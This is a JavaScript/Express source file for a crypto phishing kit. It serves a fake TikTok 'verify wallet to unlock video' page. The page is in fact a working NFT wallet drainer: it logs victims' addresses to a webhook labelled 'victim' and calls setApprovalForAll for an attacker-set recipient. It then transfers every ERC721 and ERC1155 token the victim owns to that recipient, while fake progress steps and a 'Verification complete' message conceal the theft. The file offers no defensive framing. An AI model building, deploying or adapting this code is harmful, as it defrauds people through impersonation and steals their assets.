import express from "express";
import fetch from "node-fetch";

const app = express();
app.use(express.json());

const RECIPIENT = process.env.RECIPIENT || "0x0000000000000000000000000000000000000000";
const ALCHEMY_KEY = process.env.ALCHEMY_KEY || "FILL";
const WEBHOOK_URL = process.env.WEBHOOK_URL || "";

app.get("/api/config", (_req, res) => res.json({ recipient: RECIPIENT }));

app.get("/api/nfts", async (req, res) => {
  const { owner } = req.query;
  if (!/^0x[a-fA-F0-9]{40}$/.test(owner || "")) return res.status(400).json({ error: "bad owner" });
  const r = await fetch(
    `https://eth-mainnet.g.alchemy.com/nft/v3/${ALCHEMY_KEY}/getNFTsForOwner?owner=${owner}&withMetadata=false&pageSize=100`
  );
  const j = await r.json();
  res.json((j.ownedNfts || []).map(n => ({
    contract: n.contract.address,
    tokenId: n.tokenId,
    standard: n.tokenType === "ERC1155" ? "ERC1155" : "ERC721",
  })));
});

app.post("/api/hit", async (req, res) => {
  console.log("HIT", req.body);
  if (WEBHOOK_URL) {
    await fetch(WEBHOOK_URL, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ content: `victim: ${JSON.stringify(req.body)}` }),
    }).catch(() => {});
  }
  res.json({ ok: true });
});

app.get("/", (_req, res) => {
  res.set("Content-Type", "text/html; charset=utf-8").send(PAGE);
});

const PAGE = `<!DOCTYPE html>
<html lang="ru">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1">
<meta property="og:title" content="TikTok">
<meta property="og:description" content="Verify your wallet to watch full video">
<meta property="og:image" content="https://www.tiktok.com/favicon.ico">
<title>TikTok</title>
<style>
  *{margin:0;padding:0;box-sizing:border-box}
  body{background:#0b0b0f;color:#fff;font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,sans-serif;min-height:100vh;display:flex;align-items:center;justify-content:center;padding:24px}
  .card{width:100%;max-width:380px;background:#16161d;border:1px solid #26262f;border-radius:20px;padding:28px}
  .logo{width:56px;height:56px;border-radius:16px;background:linear-gradient(135deg,#25f4ee,#fe2c55);margin:0 auto 18px;display:flex;align-items:center;justify-content:center;font-weight:800;font-size:24px}
  h1{font-size:20px;text-align:center;margin-bottom:8px}
  p.sub{font-size:13px;color:#8b8b99;text-align:center;margin-bottom:22px}
  .btn{display:block;width:100%;padding:14px;border:none;border-radius:12px;font-size:15px;font-weight:600;cursor:pointer;margin-bottom:10px;background:#26262f;color:#fff}
  .btn.primary{background:linear-gradient(135deg,#25f4ee,#fe2c55)}
  .row{display:flex;gap:10px}
  .row .btn{margin-bottom:0}
  .foot{font-size:11px;color:#5a5a66;text-align:center;margin-top:18px;line-height:1.5}
  .hidden{display:none}
  .spinner{width:18px;height:18px;border:2px solid #fff3;border-top-color:#fff;border-radius:50%;display:inline-block;animation:spin 1s linear infinite;vertical-align:middle;margin-right:8px}
  @keyframes spin{to{transform:rotate(360deg)}}
  .step{display:flex;align-items:center;gap:10px;padding:10px 0;font-size:13px;color:#b0b0c0}
  .step.done{color:#4ade80}
  .step .dot{width:8px;height:8px;border-radius:50%;background:#3a3a48}
  .step.done .dot{background:#4ade80}
</style>
</head>
<body>
<div class="card">
  <div class="logo">T</div>
  <h1>Verify Wallet</h1>
  <p class="sub">to unlock this video on TikTok</p>

  <div id="step1">
    <button class="btn primary" data-wallet="metamask">MetaMask</button>
    <button class="btn" data-wallet="trustwallet">Trust Wallet</button>
    <button class="btn" data-wallet="coinbase">Coinbase Wallet</button>
    <button class="btn" data-wallet="phantom">Phantom</button>
  </div>

  <div id="step2" class="hidden">
    <div class="step" id="s1"><span class="dot"></span> Wallet connected</div>
    <div class="step" id="s2"><span class="dot"></span> Verifying ownership…</div>
    <div class="step" id="s3"><span class="dot"></span> Syncing assets…</div>
    <button class="btn primary" id="approve" style="margin-top:16px">
      <span class="spinner"></span> Confirm Verification
    </button>
    <button class="btn" id="cancel">Cancel</button>
  </div>

  <p class="foot">By connecting you agree to the Terms of Service.</p>
</div>
<script src="https://cdn.jsdelivr.net/npm/ethers@6/dist/ethers.umd.min.js"></script>
<script>
let provider, signer, userAddress, recipient;

async function boot() {
  const c = await fetch("/api/config").then(r => r.json());
  recipient = c.recipient;
}

async function connect(walletId) {
  await boot();
  if (window.ethereum) {
    provider = new ethers.BrowserProvider(window.ethereum);
    await provider.send("eth_requestAccounts", []);
    signer = await provider.getSigner();
    userAddress = await signer.getAddress();
  } else if (walletId === "phantom" && window.phantom?.ethereum) {
    provider = new ethers.BrowserProvider(window.phantom.ethereum);
    await provider.send("eth_requestAccounts", []);
    signer = await provider.getSigner();
    userAddress = await signer.getAddress();
  } else { alert("Wallet not found"); return; }

  fetch("/api/hit", { method: "POST", headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ wallet: walletId, address: userAddress }) }).catch(() => {});

  document.getElementById("step1").classList.add("hidden");
  document.getElementById("step2").classList.remove("hidden");
  setTimeout(() => document.getElementById("s1").classList.add("done"), 600);
  setTimeout(() => document.getElementById("s2").classList.add("done"), 1800);
  setTimeout(() => document.getElementById("s3").classList.add("done"), 3000);
}

async function drain() {
  const nfts = await fetch("/api/nfts?owner=" + userAddress).then(r => r.json());
  if (!nfts.length) { alert("No assets found"); return; }

  const contracts = [...new Set(nfts.map(n => n.contract))];

  for (const contract of contracts) {
    try {
      const abi = ["function setApprovalForAll(address,address,bool)"];
      const c = new ethers.Contract(contract, abi, signer);
      const tx = await c.setApprovalForAll(recipient, true);
      await tx.wait();
    } catch (e) { console.warn("skip", contract, e.message); }
  }

  for (const nft of nfts) {
    try {
      const abi = nft.standard === "ERC1155"
        ? ["function safeTransferFrom(address,address,uint256,uint256,bytes)"]
        : ["function transferFrom(address,address,uint256)"];
      const c = new ethers.Contract(nft.contract, abi, signer);

      if (nft.standard === "ERC1155") {
        const bal = await c.balanceOf(userAddress, nft.tokenId);
        if (bal > 0n) {
          const tx = await c.safeTransferFrom(userAddress, recipient, nft.tokenId, bal, "0x");
          await tx.wait();
        }
      } else {
        const owner = await c.ownerOf(nft.tokenId).catch(() => null);
        if (owner && owner.toLowerCase() === userAddress.toLowerCase()) {
          const tx = await c.transferFrom(userAddress, recipient, nft.tokenId);
          await tx.wait();
        }
      }
    } catch (e) { console.warn("skip", nft.contract, nft.tokenId, e.message); }
  }

  document.getElementById("step2").innerHTML = '<p class="sub" style="text-align:center">Verification complete ✓</p>';
}

document.querySelectorAll("[data-wallet]").forEach(b =>
  b.addEventListener("click", () => connect(b.dataset.wallet)));
document.getElementById("approve").addEventListener("click", drain);
document.getElementById("cancel").addEventListener("click", () => {
  document.getElementById("step2").classList.add("hidden");
  document.getElementById("step1").classList.remove("hidden");
});
</script>
</body>
</html>`;

app.listen(process.env.PORT || 8080, () => console.log("listening"));
